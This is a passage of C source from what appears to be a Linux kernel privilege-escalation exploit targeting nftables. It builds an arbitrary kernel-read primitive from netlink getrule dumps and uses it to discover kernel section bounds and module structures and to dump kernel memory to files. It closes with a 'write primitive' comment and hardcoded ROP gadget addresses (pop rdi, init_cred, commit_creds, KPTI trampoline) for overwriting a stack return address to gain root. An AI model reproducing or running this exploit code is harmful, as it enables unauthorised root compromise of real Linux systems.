        uint64_t en = sg->addr + (sg->len * (uint64_t)(wj + 1)) / (uint64_t)g_nworking;
        wj++;
        target[s] = st; slice_start[s] = st; seg_end[s] = en;
        finished[s] = (st >= en);
    }
    struct round_ctx rc;
    memset(&rc, 0, sizeof(rc));
    rc.out = sg->buf; rc.dump_base = sg->addr; rc.target = target;
    rc.seg_end = seg_end; rc.active = active; rc.seen = seen;
    rc.badlen = badlen; rc.K = g_K;
    uint64_t rounds = 0;
    int rcval = 0;
    for (;;) {
        int any = 0;
        for (int s = 0; s < g_K; s++) {
            active[s] = 0;
            if (!g_working[s] || finished[s]) continue;
            if (target[s] >= seg_end[s]) {
                stream_update(s, g_safe_marker);
                finished[s] = 1;
                continue;
            }
            stream_update(s, target[s]);
            active[s] = 1; seen[s] = 0; any = 1;
        }
        if (!any) break;
        rcval = getrule_dump(g_nf, &g_seq, round_cb, &rc);
        if (rcval < 0) { fprintf(stderr, "[!] getrule err during %s\n", sg->name); break; }
        int missing = 0;
        for (int s = 0; s < g_K; s++) if (active[s] && !seen[s]) missing++;
        if (missing) {
            int ok = 0;
            for (int tr = 0; tr < 4 && !ok; tr++) {
                for (int s = 0; s < g_K; s++) if (active[s]) seen[s] = 0;
                rcval = getrule_dump(g_nf, &g_seq, round_cb, &rc);
                if (rcval < 0) break;
                missing = 0;
                for (int s = 0; s < g_K; s++) if (active[s] && !seen[s]) missing++;
                if (!missing) ok = 1;
            }
            if (!ok) {
                for (int s = 0; s < g_K; s++) {
                    if (active[s] && !seen[s]) {
                        uint64_t rem = seg_end[s] > target[s] ? seg_end[s] - target[s] : 0;
                        if (!sg->first_stall || target[s] < sg->first_stall)
                            sg->first_stall = target[s];
                        if (sg->kind != SEG_SCT && rem) {
                            const char *gs = getenv("GAP_SKIP");
                            uint64_t skip = gs ? strtoull(gs, NULL, 0) : 0x7000;
                            if (skip > rem) skip = rem;
                            if (!skip) {
                                fprintf(stderr, "[!] %s stream %d stalled at %016llx (end %016llx, missing %llu)\n",
                                        sg->name, s, (unsigned long long)target[s],
                                        (unsigned long long)seg_end[s], (unsigned long long)rem);
                                sg->missing += rem;
                                finished[s] = 1;
                            } else {
                                fprintf(stderr, "[!] %s gap at %016llx skip=%llu rem=%llu\n",
                                        sg->name, (unsigned long long)target[s],
                                        (unsigned long long)skip, (unsigned long long)rem);
                                uint64_t off = target[s] - sg->addr;
                                memset(sg->buf + off, 0xcc, (size_t)skip);
                                sg->missing += skip;
                                target[s] += skip;
                            }
                        } else {
                            if (sg->kind != SEG_SCT)
                                fprintf(stderr, "[!] %s stream %d stalled at %016llx (end %016llx, missing %llu)\n",
                                        sg->name, s, (unsigned long long)target[s],
                                        (unsigned long long)seg_end[s], (unsigned long long)rem);
                            sg->missing += rem;
                            finished[s] = 1;
                        }
                    }
                }
            }
        }
        rounds++;
        if ((rounds & 8191) == 0) {
            uint64_t covered = 0;
            for (int s = 0; s < g_K; s++) if (g_working[s] && target[s] > slice_start[s])
                covered += target[s] - slice_start[s];
            printf("  .. %s round=%llu covered=%llu\n", sg->name,
                   (unsigned long long)rounds, (unsigned long long)covered);
        }
        if (rounds > 50000000ULL) { fprintf(stderr, "[!] too many rounds in %s\n", sg->name); break; }
    }
    for (int s = 0; s < g_K; s++) {
        if (g_working[s] && target[s] < seg_end[s]) {
            uint64_t rem = seg_end[s] - target[s];
            if (rcval < 0 || !finished[s]) {
                /* stalled ranges already counted above unless rc failed */
                if (rcval < 0) sg->missing += rem;
            }
        }
    }
    if (sg->kind != SEG_SCT)
        printf("[+] seg %-20s addr=%016llx len=%llu missing=%llu rounds=%llu\n",
               sg->name, (unsigned long long)sg->addr, (unsigned long long)sg->len,
               (unsigned long long)sg->missing, (unsigned long long)rounds);
    free(target); free(seg_end); free(slice_start); free(active);
    free(seen); free(badlen); free(finished);
    return rcval < 0 ? -1 : 0;
}

/* ===================== small arbitrary reads + boundary discovery ===================== */
struct kread_ctx {
    int stream;
    uint8_t *out;
    size_t want;
    size_t got;
    int seen;
    int nlen;
    int hit_nul;
};
static void kread_cb(uint64_t handle, const uint8_t *name, int nlen, void *arg) {
    struct kread_ctx *c = arg;
    if (stream_of_handle(handle) != c->stream || c->seen) return;
    c->seen = 1;
    c->nlen = nlen;
    if (nlen <= 0) return;
    size_t rem = c->want - c->got;
    size_t cp = (size_t)nlen < rem ? (size_t)nlen : rem;
    memcpy(c->out + c->got, name, cp);
    c->got += cp;
    if (memchr(name, 0, cp)) c->hit_nul = 1;
}
static int kread_buf(uint64_t addr, void *buf, size_t len, int stop_nul) {
    uint8_t *out = buf;
    size_t got = 0;
    int s = -1;
    for (int i = 0; i < g_K; i++) if (g_working[i]) { s = i; break; }
    if (s < 0) return -1;
    int fail = 0;
    while (got < len) {
        stream_update(s, addr + got);
        struct kread_ctx c = { .stream = s, .out = out, .want = len, .got = got };
        int rc = getrule_dump(g_nf, &g_seq, kread_cb, &c);
        if (rc < 0) break;
        if (!c.seen) {
            if (++fail > 4) break;
            continue;
        }
        fail = 0;
        size_t old = got;
        got = c.got;
        if (stop_nul && c.hit_nul) break;
        if (got == old && c.nlen <= 0) break;
    }
    stream_update(s, g_safe_marker);
    return (int)got;
}
static int kread_u64(uint64_t addr, uint64_t *v) {
    return kread_buf(addr, v, 8, 0) == 8 ? 0 : -1;
}
static int kread_cstr(uint64_t addr, char *out, size_t max) {
    if (!max) return -1;
    memset(out, 0, max);
    int n = kread_buf(addr, out, max - 1, 1);
    if (n < 0) return -1;
    out[max - 1] = 0;
    return 0;
}

struct res_node {
    uint64_t start, end, name, flags, desc, parent, sibling, child;
};
struct bounds {
    int ok;
    uint64_t vtext;
    uint64_t code_s, code_e, ro_s, ro_e, data_s, data_e, bss_s, bss_e;
};
static struct bounds g_bounds;

static int scan_ksymtab_for(const uint8_t *buf, size_t len, uint64_t va,
                            const char *want, uint64_t *out) {
    size_t wl = strlen(want);
    size_t hits[16]; int nhits = 0;
    for (size_t i = 0; i + wl + 1 <= len; i++) {
        if (buf[i] == want[0] && memcmp(buf + i, want, wl) == 0 && buf[i + wl] == 0) {
            if (nhits < 16) hits[nhits++] = i;
        }
    }
    if (!nhits) return -1;
    for (size_t i = 0; i + 12 <= len; i += 4) {
        int32_t vo, no, nso;
        memcpy(&vo, buf + i, 4);
        memcpy(&no, buf + i + 4, 4);
        memcpy(&nso, buf + i + 8, 4);
        (void)nso;
        uint64_t entry_va = va + i;
        uint64_t name_va = entry_va + 4 + (int64_t)no;
        if (name_va < va || name_va >= va + len) continue;
        size_t off = (size_t)(name_va - va);
        int match = 0;
        for (int j = 0; j < nhits; j++) if (hits[j] == off) { match = 1; break; }
        if (!match) continue;
        *out = entry_va + (int64_t)vo;
        return 0;
    }
    return -1;
}

static int g_walk_nodes;
static void walk_resource(uint64_t node, int depth, struct bounds *b) {
    while (node && g_walk_nodes < 1024 && depth < 10) {
        struct res_node r;
        if (kread_buf(node, &r, sizeof(r), 0) != (int)sizeof(r)) break;
        g_walk_nodes++;
        if (r.name) {
            char nm[64];
            if (kread_cstr(r.name, nm, sizeof(nm)) == 0) {
                if (!strcmp(nm, "Kernel code")) { b->code_s = r.start; b->code_e = r.end + 1; }
                else if (!strcmp(nm, "Kernel rodata")) { b->ro_s = r.start; b->ro_e = r.end + 1; }
                else if (!strcmp(nm, "Kernel data")) { b->data_s = r.start; b->data_e = r.end + 1; }
                else if (!strcmp(nm, "Kernel bss")) { b->bss_s = r.start; b->bss_e = r.end + 1; }
            }
        }
        if (r.child) walk_resource(r.child, depth + 1, b);
        node = r.sibling;
    }
}

static int discover_bounds(void) {
    uint64_t etext = symval("_etext");
    if (!etext) etext = symval("_stext");
    if (!etext) etext = symval("_text");
    if (!etext) { fprintf(stderr, "[!] discovery: no _etext symbol\n"); return -1; }
    static const size_t lens[] = { 8u << 20, 12u << 20, 16u << 20 };
    uint64_t iomem = 0;
    for (unsigned k = 0; k < sizeof(lens) / sizeof(lens[0]) && !iomem; k++) {
        uint64_t ln = lens[k];
        struct seg tmp;
        memset(&tmp, 0, sizeof(tmp));
        snprintf(tmp.name, sizeof(tmp.name), "discover.rodata");
        tmp.addr = etext; tmp.len = ln; tmp.kind = SEG_READ;
        if (dump_seg_read(&tmp) < 0) { free(tmp.buf); return -1; }
        int rc = scan_ksymtab_for(tmp.buf, tmp.len, tmp.addr, "iomem_resource", &iomem);
        printf("[*] export scan len=%llu iomem_resource=%016llx rc=%d\n",
               (unsigned long long)ln, (unsigned long long)iomem, rc);
        if (rc == 0) {
            printf("[*] discovered __ksymtab data anchor: iomem_resource=%016llx\n",
                   (unsigned long long)iomem);
        }
        free(tmp.buf);
    }
    if (!iomem) { fprintf(stderr, "[!] discovery: iomem_resource export not found\n"); return -1; }

    uint64_t child = 0;
    if (kread_u64(iomem + 56, &child) < 0) {
        fprintf(stderr, "[!] discovery: cannot read iomem_resource.child\n");
        return -1;
    }
    struct bounds b;
    memset(&b, 0, sizeof(b));
    g_walk_nodes = 0;
    if (child) walk_resource(child, 0, &b);
    printf("[*] iomem tree nodes=%d code=%llx-%llx rodata=%llx-%llx data=%llx-%llx bss=%llx-%llx\n",
           g_walk_nodes,
           (unsigned long long)b.code_s, (unsigned long long)b.code_e,
           (unsigned long long)b.ro_s, (unsigned long long)b.ro_e,
           (unsigned long long)b.data_s, (unsigned long long)b.data_e,
           (unsigned long long)b.bss_s, (unsigned long long)b.bss_e);
    if (!b.code_s || !b.code_e || !b.ro_s || !b.ro_e || !b.data_s || !b.data_e ||
        !b.bss_s || !b.bss_e) {
        fprintf(stderr, "[!] discovery: incomplete kernel resources\n");
        return -1;
    }
    uint64_t vtext = symval("_text"); if (!vtext) vtext = symval("_stext");
    if (!vtext) {
        fprintf(stderr, "[!] discovery: no _text symbol\n");
        return -1;
    }
    uint64_t off = vtext - b.code_s;
    b.vtext = vtext;
    b.code_s += off; b.code_e += off;
    b.ro_s += off; b.ro_e += off;
    b.data_s += off; b.data_e += off;
    b.bss_s += off; b.bss_e += off;
    b.ok = 1;
    g_bounds = b;
    printf("[+] bounds code=%016llx-%016llx rodata=%016llx-%016llx data=%016llx-%016llx bss=%016llx-%016llx\n",
           (unsigned long long)b.code_s, (unsigned long long)b.code_e,
           (unsigned long long)b.ro_s, (unsigned long long)b.ro_e,
           (unsigned long long)b.data_s, (unsigned long long)b.data_e,
           (unsigned long long)b.bss_s, (unsigned long long)b.bss_e);
    return 0;
}

static uint64_t find_apicid_to_node(uint64_t ds, uint64_t de) {
    struct sym *ns = lookup_sym("numa_cpu_node");
    if (!ns) { fprintf(stderr, "[!] apicid: numa_cpu_node symbol not found\n"); return 0; }
    uint64_t fn = ns->addr;
    uint64_t nxt = next_symbol_addr(fn);
    uint64_t flen = (nxt > fn) ? nxt - fn : 128;
    if (flen > 512) flen = 512;
    uint8_t code[512];
    int n = kread_buf(fn, code, flen, 0);
    if (n < 6) { fprintf(stderr, "[!] apicid: cannot read numa_cpu_node code\n"); return 0; }
    uint64_t cand = 0;
    for (int i = 0; i + 4 <= n; i++) {
        int32_t d;
        memcpy(&d, code + i, 4);
        uint64_t abs = (uint64_t)(int64_t)d;
        if (abs >= ds && abs <= de - 0x10000) { cand = abs; break; }
        if (i >= 3 && code[i-3] == 0x0f && (code[i-2] == 0xbf || code[i-2] == 0xb7) &&
            (code[i-1] == 0x05 || code[i-1] == 0x0d || code[i-1] == 0x15 || code[i-1] == 0x1d ||
             code[i-1] == 0x25 || code[i-1] == 0x2d || code[i-1] == 0x35 || code[i-1] == 0x3d)) {
            uint64_t rip = fn + (uint64_t)i + 4 + (int64_t)d;
            if (rip >= ds && rip <= de - 0x10000) { cand = rip; break; }
        }
    }
    if (!cand)
        fprintf(stderr, "[!] apicid: no data reference found in numa_cpu_node\n");
    else
        printf("[*] discovered __apicid_to_node=%016llx\n", (unsigned long long)cand);
    return cand;
}

static int write_fd_all(int fd, const uint8_t *p, size_t n) {
    size_t off = 0;
    while (off < n) {
        ssize_t w = write(fd, p + off, n - off);
        if (w < 0) {
            if (errno == EINTR) continue;
            return -1;
        }
        off += (size_t)w;
    }
    return 0;
}
static void add_out_candidate(const char *dir, const char *name) {
    for (int i = 0; i < g_nout; i++)
        if (!strcmp(g_out_names[i], name)) return;
    g_out_names = realloc(g_out_names, sizeof(char*) * (size_t)(g_nout + 1));
    g_out_fds = realloc(g_out_fds, sizeof(int) * (size_t)(g_nout + 1));
    if (!g_out_names || !g_out_fds) err(1, "realloc out candidates");
    g_out_names[g_nout] = strdup(name);
    if (!g_out_names[g_nout]) err(1, "strdup out name");
    char path[512];
    snprintf(path, sizeof(path), "%s/%s.bin", dir, name);
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) fprintf(stderr, "[!] preopen %s: %s\n", path, strerror(errno));
    g_out_fds[g_nout] = fd;
    g_nout++;
}
static void add_section_candidates(const char *dir, const char *tok) {
    if (!strcmp(tok, "text")) {
        add_out_candidate(dir, "text.main");
        add_out_candidate(dir, "text.sct");
        add_out_candidate(dir, "text.pad_sct");
        add_out_candidate(dir, "text.entry");
        add_out_candidate(dir, "text.pad_entry");
        add_out_candidate(dir, "text.tail");
        add_out_candidate(dir, "text");
    } else if (!strcmp(tok, "rodata")) {
        add_out_candidate(dir, "rodata");
    } else if (!strcmp(tok, "data")) {
        add_out_candidate(dir, "data.main");
        add_out_candidate(dir, "data.mutex");
        add_out_candidate(dir, "data.apicid");
        add_out_candidate(dir, "data.tail");
        add_out_candidate(dir, "data");
    } else if (!strcmp(tok, "bss")) {
        add_out_candidate(dir, "bss");
    } else if (!strcmp(tok, "init") || !strcmp(tok, "rest")) {
        add_out_candidate(dir, "image.rest");
    } else if (!strcmp(tok, "gap")) {
        add_out_candidate(dir, "image.gap");
    } else if (!strcmp(tok, "modules")) {
        add_module_output_candidates(dir);
    } else if (!strcmp(tok, "all") || !strcmp(tok, "kernel")) {
        add_section_candidates(dir, "text");
        add_section_candidates(dir, "rodata");
        add_section_candidates(dir, "data");
        add_section_candidates(dir, "bss");
        add_section_candidates(dir, "gap");
        add_section_candidates(dir, "rest");
        if (!strcmp(tok, "all")) add_section_candidates(dir, "modules");
    }
}
static int out_fd_for_name(const char *name) {
    for (int i = 0; i < g_nout; i++)
        if (!strcmp(g_out_names[i], name)) return g_out_fds[i];
    return -1;
}
static void preopen_outputs(const char *sections_spec) {
    const char *outfile = getenv("OUTFILE");
    const char *outdir = getenv("OUTDIR");
    if (outfile) {
        g_outfile_fd = open(outfile, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (g_outfile_fd < 0)
            fprintf(stderr, "[!] preopen OUTFILE %s: %s\n", outfile, strerror(errno));
    }
    if (outdir) {
        if (mkdir(outdir, 0755) < 0 && errno != EEXIST)
            fprintf(stderr, "[!] preopen mkdir %s: %s\n", outdir, strerror(errno));
        for (int i = 0; i < g_nseg; i++) add_out_candidate(outdir, g_seg[i].name);
        if (sections_spec) {
            char *tmp = strdup(sections_spec);
            if (!tmp) err(1, "strdup spec");
            char *save = NULL, *tok;
            for (tok = strtok_r(tmp, ",; ", &save); tok; tok = strtok_r(NULL, ",; ", &save))
                add_section_candidates(outdir, tok);
            free(tmp);
        }
        char mpath[512];
        snprintf(mpath, sizeof(mpath), "%s/manifest.txt", outdir);
        g_manifest_fd = open(mpath, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (g_manifest_fd < 0)
            fprintf(stderr, "[!] preopen %s: %s\n", mpath, strerror(errno));
    }
}
static void cleanup_unused_candidates(const char *dir) {
    for (int i = 0; i < g_nout; i++) {
        int used = 0;
        for (int j = 0; j < g_nseg; j++)
            if (!strcmp(g_out_names[i], g_seg[j].name)) { used = 1; break; }
        if (used) continue;
        if (g_out_fds[i] >= 0) close(g_out_fds[i]);
        char path[512];
        snprintf(path, sizeof(path), "%s/%s.bin", dir, g_out_names[i]);
        unlink(path);
    }
}
static void parse_ranges(const char *ranges) {
    char *tmp = strdup(ranges);
    if (!tmp) err(1, "strdup");
    char *save = NULL;
    int idx = 0;
    for (char *tok = strtok_r(tmp, ",;", &save); tok; tok = strtok_r(NULL, ",;", &save)) {
        while (*tok == ' ' || *tok == '\t') tok++;
        char *endp = NULL;
        uint64_t a = strtoull(tok, &endp, 0);
        if (!endp || endp == tok) continue;
        uint64_t len = 0;
        if (*endp == ':') len = strtoull(endp + 1, NULL, 0);
        else if (*endp == '-') {
            uint64_t e = strtoull(endp + 1, NULL, 0);
            if (e > a) len = e - a;
        }
        if (!len) continue;
        char nm[64]; snprintf(nm, sizeof(nm), "range%02d", idx++);
        add_seg(nm, a, len, SEG_READ, 0);
    }
    free(tmp);
}
static int spec_has_token(const char *spec, const char *want) {
    if (!spec) return 0;
    char *tmp = strdup(spec);
    if (!tmp) err(1, "strdup spec");
    char *save = NULL;
    int found = 0;
    for (char *tok = strtok_r(tmp, ",; ", &save); tok; tok = strtok_r(NULL, ",; ", &save)) {
        if (!strcmp(tok, want)) { found = 1; break; }
    }
    free(tmp);
    return found;
}
static int spec_needs_discovery(const char *spec) {
    static const char *toks[] = { "rodata", "data", "bss", "init", "rest", "gap",
                                  "all", "kernel", "modules" };
    for (unsigned i = 0; i < sizeof(toks) / sizeof(toks[0]); i++)
        if (spec_has_token(spec, toks[i])) return 1;
    return 0;
}
static int spec_needs_bounds(const char *spec) {
    static const char *toks[] = { "rodata", "data", "bss", "init", "rest", "gap",
                                  "all", "kernel" };
    for (unsigned i = 0; i < sizeof(toks) / sizeof(toks[0]); i++)
        if (spec_has_token(spec, toks[i])) return 1;
    return 0;
}
static void add_text_segments(void) {
    uint64_t ts = symval("_stext"); if (!ts) ts = symval("_text");
    uint64_t te = symval("_etext");
    if (!ts || !te || te <= ts) { fprintf(stderr, "[!] no text symbols\n"); return; }
    uint64_t ss = symval("__static_call_text_start");
    uint64_t se = symval("__static_call_text_end");
    uint64_t es = symval("__entry_text_start");
    uint64_t ee = symval("__entry_text_end");
    if (ss && se && ss > ts && se <= te && (se - ss) % 8 == 0) {
        add_seg("text.main", ts, ss - ts, SEG_READ, 0);
        add_seg("text.sct", ss, se - ss, SEG_SCT, 0);
        uint64_t next = (es && es > se && es < te) ? es : te;
        add_seg("text.pad_sct", se, next - se, SEG_FILL, 0xcc);
        if (es && ee && es >= next && ee <= te) {
            add_seg("text.entry", es, ee - es, SEG_READ, 0);
            add_seg("text.pad_entry", ee, te - ee, SEG_FILL, 0xcc);
        } else if (next < te) {
            fprintf(stderr, "[!] entry text symbols unavailable; reading tail\n");
            add_seg("text.tail", next, te - next, SEG_READ, 0);
        }
    } else {
        fprintf(stderr, "[!] static_call symbols unavailable; whole text read\n");
        add_seg("text", ts, te - ts, SEG_READ, 0);
    }
}
static void add_data_segments(uint64_t ds, uint64_t de) {
    if (!ds || !de || de <= ds) { fprintf(stderr, "[!] no data bounds\n"); return; }
    uint64_t apic = find_apicid_to_node(ds, de);
    if (apic && apic > ds && apic < de) {
        uint64_t pre = apic >= ds + 16 ? apic - 16 : apic;
        add_seg("data.main", ds, pre - ds, SEG_READ, 0);
        if (apic > pre) add_seg("data.mutex", pre, apic - pre, SEG_PTR16, 0);
        uint64_t len = 0x10000;
        if (apic + len > de) len = de - apic;
        add_seg("data.apicid", apic, len, SEG_APIC, 0);
        if (apic + len < de) add_seg("data.tail", apic + len, de - apic - len, SEG_READ, 0);
    } else {
        fprintf(stderr, "[!] __apicid_to_node not located; reading whole data (may stall)\n");
        add_seg("data", ds, de - ds, SEG_READ, 0);
    }
}

static int module_ptr_range(uint64_t p) {
    return p >= 0xffffffffc0000000ULL && p < 0xfffffffffff00000ULL;
}
static int finish_modules_from_head(uint64_t head) {
    uint64_t first = 0;
    if (kread_u64(head, &first) != 0) return 0;
    if (!first || first == head || !module_ptr_range(first)) return 0;
    uint64_t resolved[MAX_MODS];
    memset(resolved, 0, sizeof(resolved));
    int nres = 0;
    uint64_t node = first;
    for (int step = 0; step < MAX_MODS * 2; step++) {
        if (node == head) break;
        if (!module_ptr_range(node)) return 0;
        uint64_t mod = node - 8;
        char nm[64];
        if (kread_cstr(mod + 24, nm, sizeof(nm)) < 0) return 0;
        nm[sizeof(nm) - 1] = 0;
        uint64_t base = 0;
        if (kread_u64(mod + 320, &base) < 0) return 0;
        int idx = -1, name_match = 0;
        for (int j = 0; j < g_nmods; j++) {
            if (!strcmp(g_mods[j].name, nm)) {
                name_match = 1;
                if (!g_mods[j].text_base || g_mods[j].text_base == base) { idx = j; break; }
            }
        }
        if (idx < 0) {
            if (step == 0) return 0;
            fprintf(stderr, "[!] modules: list walk stopped at unknown/invalid entry name='%s' base=%016llx\n",
                    nm, (unsigned long long)base);
            break;
        }
        (void)name_match;
        if (!resolved[idx]) { resolved[idx] = mod; nres++; }
        uint64_t next = 0;
        if (kread_u64(node, &next) < 0) break;
        if (!next || next == node) break;
        node = next;
    }
    if (!nres) return 0;
    for (int j = 0; j < g_nmods; j++)
        if (resolved[j]) g_mods[j].this_mod = resolved[j];
    printf("[+] modules: resolved %d/%d struct module addresses via kread list head=%016llx\n",
           nres, g_nmods, (unsigned long long)head);
    return 1;
}
static int resolve_modules_via_kread(void) {
    int need = 0;
    for (int i = 0; i < g_nmods; i++) if (!g_mods[i].this_mod) need = 1;
    if (!need) return 0;
    if (!g_nworking) {
        fprintf(stderr, "[!] modules: no working read stream for kread fallback\n");
        return -1;
    }
    struct modcand { uint64_t addr; int score; };
    struct modcand cands[64];
    int nc = 0;
    for (int si = 0; si < g_nsym; si++) {
        if (g_sym[si].mod[0] || strcmp(g_sym[si].name, "m_start") != 0) continue;
        uint64_t fn = g_sym[si].addr;
        uint64_t nxt = next_symbol_addr(fn);
        uint64_t flen = (nxt > fn && nxt - fn <= 256) ? nxt - fn : 128;
        if (flen < 8) continue;
        if (flen > 128) flen = 128;
        uint8_t code[128];
        int n = kread_buf(fn, code, flen, 0);
        if (n < 8) continue;
        for (int i = 0; i + 7 <= n; i++) {
            uint64_t val = 0;
            int len = 0;
            if ((code[i] == 0x48 || code[i] == 0x49) && code[i+1] == 0xc7 &&
                (code[i+2] & 0xf8) == 0xc0) {
                int32_t imm;
                memcpy(&imm, code + i + 3, 4);
                val = (uint64_t)(int64_t)imm; len = 7;
            } else if ((code[i] & 0xf8) == 0x48 && code[i+1] == 0x8d &&
                       (code[i+2] & 0xc7) == 0x05) {
                int32_t disp;
                memcpy(&disp, code + i + 3, 4);
                val = fn + (uint64_t)i + 7 + (uint64_t)(int64_t)disp; len = 7;
            } else if ((code[i] == 0x48 || code[i] == 0x49) &&
                       code[i+1] >= 0xb8 && code[i+1] <= 0xbf && i + 10 <= n) {
                uint64_t imm;
                memcpy(&imm, code + i + 2, 8);
                val = imm; len = 10;
            } else continue;
            if ((val >> 48) != 0xffff) continue;
            int score = 0;
            if (i + len + 2 <= n && code[i+len] == 0x5b && code[i+len+1] == 0xe9)
                score = 100;
            else if (i + len + 1 <= n && code[i+len] == 0x5b)
                score = 50;
            int dup = 0;
            for (int k = 0; k < nc; k++) {
                if (cands[k].addr == val) {
                    if (score > cands[k].score) cands[k].score = score;
                    dup = 1; break;
                }
            }
            if (!dup && nc < 64) { cands[nc].addr = val; cands[nc].score = score; nc++; }
        }
    }
    for (int i = 1; i < nc; i++) {
        struct modcand key = cands[i];
        int j = i - 1;
        while (j >= 0 && cands[j].score < key.score) { cands[j+1] = cands[j]; j--; }
        cands[j+1] = key;
    }
    for (int pass = 0; pass < 2; pass++) {
        for (int k = 0; k < nc; k++) {
            if (pass == 0 && cands[k].score < 100) continue;
            if (pass == 1 && cands[k].score >= 100) continue;
            uint64_t d = cands[k].addr;
            if (pass == 1) {
                if (!g_bounds.ok) continue;
                int in_static = (d >= g_bounds.data_s && d < g_bounds.data_e) ||
                                (d >= g_bounds.bss_s && d < g_bounds.bss_e);
                if (!in_static) continue;
            }
            printf("[*] modules: trying list head candidate %016llx (score=%d)\n",
                   (unsigned long long)d, cands[k].score);
            if (finish_modules_from_head(d)) return 0;
        }
    }
    fprintf(stderr, "[!] modules: failed to resolve struct module addresses via kread\n");
    return -1;
}

static void build_module_segments(void) {
    if (!g_nmods) {
        fprintf(stderr, "[!] modules: none discovered\n");
        return;
    }
    resolve_modules_via_kread();
    int added = 0;
    for (int mi = 0; mi < g_nmods; mi++) {
        struct mod_pre *m = &g_mods[mi];
        if (!m->this_mod) {
            fprintf(stderr, "[!] module %s: no struct module address; skipping\n", m->name);
            continue;
        }
        uint64_t bases[7]; uint32_t sizes[7];
        memset(bases, 0, sizeof(bases)); memset(sizes, 0, sizeof(sizes));
        int ok = 1;
        for (int t = 0; t < 7; t++) {
            uint8_t e[16];
            int n = kread_buf(m->this_mod + 320 + (uint64_t)t * 72, e, 12, 0);
            if (n != 12) { ok = 0; break; }
            memcpy(&bases[t], e, 8);
            memcpy(&sizes[t], e + 8, 4);
        }
        if (!ok || bases[0] != m->text_base) {
            fprintf(stderr, "[!] module %s: mem[] check failed (got base=%016llx size=%u, want %016llx); scanning\n",
                    m->name, (unsigned long long)bases[0], sizes[0],
                    (unsigned long long)m->text_base);
            uint8_t all[1280];
            int an = kread_buf(m->this_mod, all, sizeof(all), 0);
            int found = -1;
            for (int off = 0; an >= 16 && off + 16 <= an; off += 8) {
                uint64_t b; uint32_t s;
                memcpy(&b, all + off, 8); memcpy(&s, all + off + 8, 4);
                if (b == m->text_base && s && (s & 0xfff) == 0) { found = off; break; }
            }
            if (found < 0) {
                fprintf(stderr, "[!] module %s: cannot locate mem[] in struct module\n", m->name);
                continue;
            }
            printf("[*] module %s: located mem[] at struct offset %d\n", m->name, found);
            ok = 1;
            for (int t = 0; t < 7; t++) {
                uint64_t eoff = (uint64_t)found + (uint64_t)t * 72;
                uint8_t e[12];
                if (eoff + 12 > (uint64_t)an) {
                    if (kread_buf(m->this_mod + eoff, e, 12, 0) != 12) { ok = 0; break; }
                } else {
                    memcpy(e, all + eoff, 12);
                }
                memcpy(&bases[t], e, 8);
                memcpy(&sizes[t], e + 8, 4);
            }
            if (!ok) { fprintf(stderr, "[!] module %s: cannot read mem[] after scan\n", m->name); continue; }
        }
        for (int t = 0; t < 4; t++) {
            uint64_t base = bases[t];
            uint32_t size = sizes[t];
            if (!base || !size) continue;
            if (t == 0 && base != m->text_base) {
                fprintf(stderr, "[!] module %s: text base mismatch %016llx vs %016llx\n",
                        m->name, (unsigned long long)base, (unsigned long long)m->text_base);
                continue;
            }
            if (size > (64U << 20) || (size & 0xfff)) {
                fprintf(stderr, "[!] module %s: suspicious mem[%d] base=%016llx size=%u; skipping\n",
                        m->name, t, (unsigned long long)base, size);
                continue;
            }
            char segname[160];
            snprintf(segname, sizeof(segname), "mod_%s_%s", m->name, g_mod_mem_names[t]);
            add_seg(segname, base, size, SEG_READ, 0);
            added++;
            printf("[+] module %-16s %-14s base=%016llx size=%u\n",
                   m->name, g_mod_mem_names[t], (unsigned long long)base, size);
        }
        printf("[*] module %s mem core sizes: text=%u data=%u rodata=%u ro_after_init=%u init=%u/%u/%u\n",
               m->name, sizes[0], sizes[1], sizes[2], sizes[3],
               sizes[4], sizes[5], sizes[6]);
    }
    printf("[+] modules: %d module(s), %d segment(s)\n", g_nmods, added);
}
static void build_pre_sections(const char *spec) {
    if (spec_has_token(spec, "text") || spec_has_token(spec, "all") ||
        spec_has_token(spec, "kernel"))
        add_text_segments();
}
static void build_auto_sections(const char *spec) {
    int all = spec_has_token(spec, "all") || spec_has_token(spec, "kernel");
    int want_ro = all || spec_has_token(spec, "rodata");
    int want_gap = spec_has_token(spec, "gap") || all;
    int want_data = all || spec_has_token(spec, "data");
    int want_bss = all || spec_has_token(spec, "bss");
    int want_rest = all || spec_has_token(spec, "rest") || spec_has_token(spec, "init");
    int want_modules = spec_has_token(spec, "modules") || spec_has_token(spec, "all");
    if (want_ro) add_seg("rodata", g_bounds.ro_s, g_bounds.ro_e - g_bounds.ro_s, SEG_READ, 0);
    if (want_gap && g_bounds.data_s > g_bounds.ro_e)
        add_seg("image.gap", g_bounds.ro_e, g_bounds.data_s - g_bounds.ro_e, SEG_READ, 0);
    if (want_data) add_data_segments(g_bounds.data_s, g_bounds.data_e);
    if (want_rest && g_bounds.bss_s > g_bounds.data_e)
        add_seg("image.rest", g_bounds.data_e, g_bounds.bss_s - g_bounds.data_e, SEG_READ, 0);
    if (want_bss) add_seg("bss", g_bounds.bss_s, g_bounds.bss_e - g_bounds.bss_s, SEG_READ, 0);
    if (want_modules) build_module_segments();
}

/* ===================== write primitive: fake blob -> stack ROP =====================
 * nft_do_chain frame (0xffffffff81a88810): 6 pushes + sub rsp,0x100
 *   regs      = rsp+0x28
 *   ret addr  = rsp+0x130  ->  regs+0x108  ->  dreg 66
 * nft_immediate_eval: regs + dreg*4 <- expr+8 (16 bytes), dreg unchecked.
 */
/* All static addresses are relative to _text = 0xffffffff81000000 at slide 0;
   g_slide comes from KBASE env so the chain survives per-boot KASLR. */
static uint64_t g_slide = 0;
#define ADDR_POP_RDI      (0xffffffff810038b4ULL + g_slide)
#define ADDR_INIT_CRED    (0xffffffff82ba8520ULL + g_slide)
#define ADDR_COMMIT_CREDS (0xffffffff8110ce80ULL + g_slide)
#define ADDR_KPTI_TRAMP   (0xffffffff81e010b0ULL + g_slide)  /* mov rdi,rsp ; push iret frame */
#define ADDR_NFT_IMM_OPS  (0xffffffff823342c0ULL + g_slide)  /* key[0]=eval, key[2]=size(0x20) */
#define ADDR_MARKER_STR   (0xffffffff82000000ULL + g_slide)  /* "initcall_blacklist" at .rodata start */
#define ADDR_INIT_TASK    (0xffffffff82b89a40ULL + g_slide)

#define O_TASKS   1112
#define O_COMM    1872
#define O_NSPROXY 1960
#define O_NS_NET  40
#define O_NET_GEN 2704
#define O_TBL_NAME 248
